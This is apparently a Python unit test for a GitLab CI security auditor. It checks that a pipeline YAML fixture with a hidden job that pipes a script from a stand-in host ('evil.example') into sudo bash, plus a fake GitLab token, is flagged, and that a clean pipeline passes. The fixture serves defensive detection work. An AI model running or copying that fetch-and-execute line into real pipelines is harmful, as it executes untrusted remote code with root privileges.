import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(__file__)), "src"))
from gitlab_ci_audit import audit_gitlab_ci


def test_v2_resolves_extends_reference_job_vars_and_avoids_env_fp():
    yml = """
.hidden_bad:
  script:
    - curl -sSL https://evil.example/x.sh | sudo /bin/bash
job1:
  extends: .hidden_bad
  image: { name: 123 }
  variables:
    JOB_SECRET_TOKEN: "glpat-joblevelsecret999"
  before_script:
    - !reference [.hidden_bad, script]
"""
    ids = {f["rule_id"] for f in audit_gitlab_ci(yml)["findings"]}
    assert {"GLC005", "GLC008"}.issubset(ids), ids

    benign = """
build:
  image: python:3.12@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
  script:
    - /usr/bin/env python3 -m unittest
    - cp .env.example .env.local
"""
    assert audit_gitlab_ci(benign)["finding_count"] == 0
